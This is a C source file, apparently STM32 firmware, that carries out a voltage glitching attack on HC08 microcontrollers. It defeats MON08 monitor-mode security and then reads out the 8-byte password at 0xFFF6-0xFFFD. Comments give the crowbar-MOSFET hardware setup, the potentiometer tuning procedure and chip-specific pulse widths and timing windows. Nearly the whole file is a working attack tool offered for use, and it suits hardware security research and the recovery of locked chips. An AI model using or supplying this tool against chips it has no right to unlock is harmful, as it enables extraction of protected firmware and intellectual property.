/**
 * @file app.c
 * @brief Voltage Fault Injection (glitch) applet for HC08 microcontrollers.
 *
 * @details This applet performs a voltage glitching attack during the MON08 
 *          authentication sequence to bypass the security bytes and unlock the target.
 * 
 *          HARDWARE SETUP:
 *          - Disconnect the P-side (PNP transistor) from the target's VCC line.
 *          - Power the target chip by connecting a 22-ohm resistor in series 
 *            between the power supply and the target's VCC pin.
 *          - Connect an N-channel MOSFET as a crowbar (short) between the target's 
 *            VCC and GND. The MOSFET must be placed as close as possible to the 
 *            target MCU's power pins to minimize parasitic inductance.
 *          - Place a 100-ohm multi-turn potentiometer in series with the MOSFET.
 * 
 *          TUNING THE ATTACK:
 *          - While the glitch sweep is running, observe the attack counters in the log.
 *          - Adjust the 100-ohm potentiometer until you see an alternation
 *            between `NO_BRK` (the glitch is too strong, causing a Power-On Reset) 
 *            and `UNAUTH` (the glitch is too weak, and the chip rejected the key).
 *          - The sweet spot for a successful authentication bypass lies exactly at this boundary.
 * 
 */

#include "app.h"
#include "main.h"

#include "log.h"
#include "dwt.h"

#include "mon08.h"
#include "mon08_strings.h"
#include "log_helper.h"

// ####################### User configuration #######################

// Target hardware configuration (pinout, clock, timers, UART, etc.)
#include "mon08_config.h"

// These delay limits define the time window in which the glitch pulse will be injected.
// The ideal timing corresponds to the exact moment the HC08 microcontroller validates the security bytes
// and disables memory protection. This event is marked by a significant variation in power consumption,
// and the MCU enters a wait state immediately after the check.
//
// The minimum delay begins right after the target finishes transmitting the echo of the final security byte.
// Since the transmission is exactly 10 bits long (1 start, 8 data, 1 stop), this duration is constant.
// A small tolerance is subtracted to account for potential jitter.
// A maximum delay of 100µs after the echo transmission ensures we sweep across the entire security check window.
// For optimal results, these boundaries can be fine-tuned by observing the power trace on an oscilloscope.
#define GLITCHER_MINIMUM_DELAY_TICKS hmon08.echo_timeout_duration_us * DWT_GetTicksPerUs()
#define GLITCHER_MAXIMUM_DELAY_TICKS (hmon08.echo_timeout_duration_us+100) * DWT_GetTicksPerUs()

// Glitch pulse width is highly chip-dependent and often requires empirical tuning.
// Some targets require a relatively wide pulse (in the microsecond range), while others are susceptible 
// to much narrower pulses (in the tens of nanoseconds range).
//
// For reference:
// - MC68HC908QY4A: requires a ~20us pulse width.
// - MC68HC908RF2:  requires a ~83ns pulse width (6 ticks at 72MHz).
#define GLITCHER_MINIMUM_WIDTH_TICKS 20 * DWT_GetTicksPerUs()
#define GLITCHER_MAXIMUM_WIDTH_TICKS 40 * DWT_GetTicksPerUs()

// These step values determine the sweep resolution and the total number of glitching iterations. 
#define GLITCHER_DELAY_STEP_TICKS 10
#define GLITCHER_WIDTH_STEP_TICKS 1

// ##################################################################

extern UART_HandleTypeDef UART_DEBUG;

Mon08_HandleTypeDef hmon08 = {0};
Mon08_GlitchConfig_t glitch_config = {0};

log_handler logger = {0};
char log_buffer[256];

void loadGlitchConfig(Mon08_HandleTypeDef *hmon, Mon08_GlitchConfig_t *config);
uint8_t readSecurityBytes(log_handler *logger, Mon08_HandleTypeDef *hmon, uint8_t *security_bytes);

void app_begin() {
    DWT_Init();
    HAL_Delay(1000);
    
    // Note: The logging system heavily relies on ANSI escape sequences (VT100/xterm) 
    // to format the output, apply colors, and move the cursor (e.g., for the progress bar). 
    // Ensure the use of a serial terminal emulator that supports ANSI escape codes 
    // (like PuTTY, Tera Term, minicom, or a modern VS Code serial terminal). 
    // Otherwise, the console output will be cluttered with raw escape characters like '\033[2F'.
    log_begin(&logger, &UART_DEBUG, NULL, log_buffer, sizeof(log_buffer));
    log_println(&logger, LOG_INFO, "HC08 Glitcher - Boot complete");
    
    // Initialize the MON08 module at 4 MHz. This is a good compromise between attack speed
    // and the error margin required to inject glitches reliably with a 72 MHz microcontroller.
    // Generating the target clock directly from the STM32 is crucial to keep the fault injection 
    // perfectly synchronized with the executed authentication commands.

    uint8_t ret = mon08_begin(&hmon08, &hmon08_config, MON08_CLOCK_4MHZ, MON08_CLOCK_MODE_GENERATED);
    log_println(&logger, ret ? LOG_SUCCESS : LOG_ERROR, "HC08 - Init %s", ret ? "ok." : "failed.");
	if (!ret) return;

	// Enable the charge pump connected to the STM32 to force the target into Monitor Mode.
	// A voltage of at least Vcc + 2.5V is required, without exceeding 8V.
	// It can also be supplied externally; in that case, the charge pump must be disabled.
	// Supplying it externally can be useful for monitoring power consumption 
	// and waveforms on an oscilloscope without the switching noise introduced by the charge pump.
	mon08_setChargePump(&hmon08, 1);

	// Enable target power
    mon08_setPower(&hmon08, MON08_POWER_ON);

	// Populate glitcher timings
	loadGlitchConfig(&hmon08, &glitch_config);

	// Apply glitcher configuration
	ret = mon08_beginGlitcher(&hmon08, &glitch_config);
	log_println(&logger ,ret ? LOG_SUCCESS : LOG_ERROR, "Glitcher - Init %s", ret ? "ok." : "failed.");
	printGlitchParameters(&logger, &glitch_config);
	if (!ret) return;

	// Print attack settings
	printMon08Info(&logger, &hmon08);

	// Run the attack
	log_println(&logger, LOG_INFO, "Glitch sweep started\n\n\n");
	while (mon08_glitch(&hmon08)){
		// During the attack, adjust the potentiometer to the threshold where the count alternates between NO-BRK and UNAUTH
		printGlitchProgress(&logger, &hmon08);
	}

	printGlitchSummary(&logger, &hmon08);
	if (hmon08.glitch_status != MON08_GLITCH_SUCCESSFUL) return;


	// If the glitch attack is successful, the target is unlocked, granting read/write access to the entire memory.
	// The memory range 0xFFF6 to 0xFFFD can now be read. 
	// In the HC08 architecture, this specific region normally stores the interrupt vectors, 
	// but it also doubles as the 8-byte security password for Monitor Mode.
	// By reading these bytes, the actual security key is recovered, allowing to legitimately unlock
	// the chip in the future without needing to perform the glitch attack again.
	uint8_t security_bytes[8];
	if (readSecurityBytes(&logger, &hmon08, security_bytes)){
		printSecurityBytes(&logger, security_bytes);
	}

}

void app_loop() {
    
}


void loadGlitchConfig(Mon08_HandleTypeDef *hmon, Mon08_GlitchConfig_t *config) {
	// Since DWT_GetTicksPerUs() is not a constant, we need to populate the struct at runtime
	config -> delay_ticks_min = GLITCHER_MINIMUM_DELAY_TICKS;
	config -> delay_ticks_max = GLITCHER_MAXIMUM_DELAY_TICKS;
	config -> width_ticks_min = GLITCHER_MINIMUM_WIDTH_TICKS;
	config -> width_ticks_max = GLITCHER_MAXIMUM_WIDTH_TICKS;
	config -> delay_ticks_step = GLITCHER_DELAY_STEP_TICKS;
	config -> width_ticks_step = GLITCHER_WIDTH_STEP_TICKS;
}

uint8_t readSecurityBytes(log_handler *logger, Mon08_HandleTypeDef *hmon, uint8_t *security_bytes) {
	log_println(logger, LOG_INFO, "Reading security bytes from 0xFFF6 to 0xFFFD...");

    for (int i = 0; i < 8; i++) {
        if (!mon08_cmdRead(&hmon08, &security_bytes[i], 0xFFF6 + i)) {
			log_println(logger, LOG_ERROR, "Error reading address 0xFF%02X", 0xF6 + i);
			log_println(logger, LOG_ERROR, "Status: %s", status_strings(hmon08.status_tx));
            return 0;
        }
    }

	log_println(logger, LOG_SUCCESS, "Security bytes read successfully!");
	return 1;
}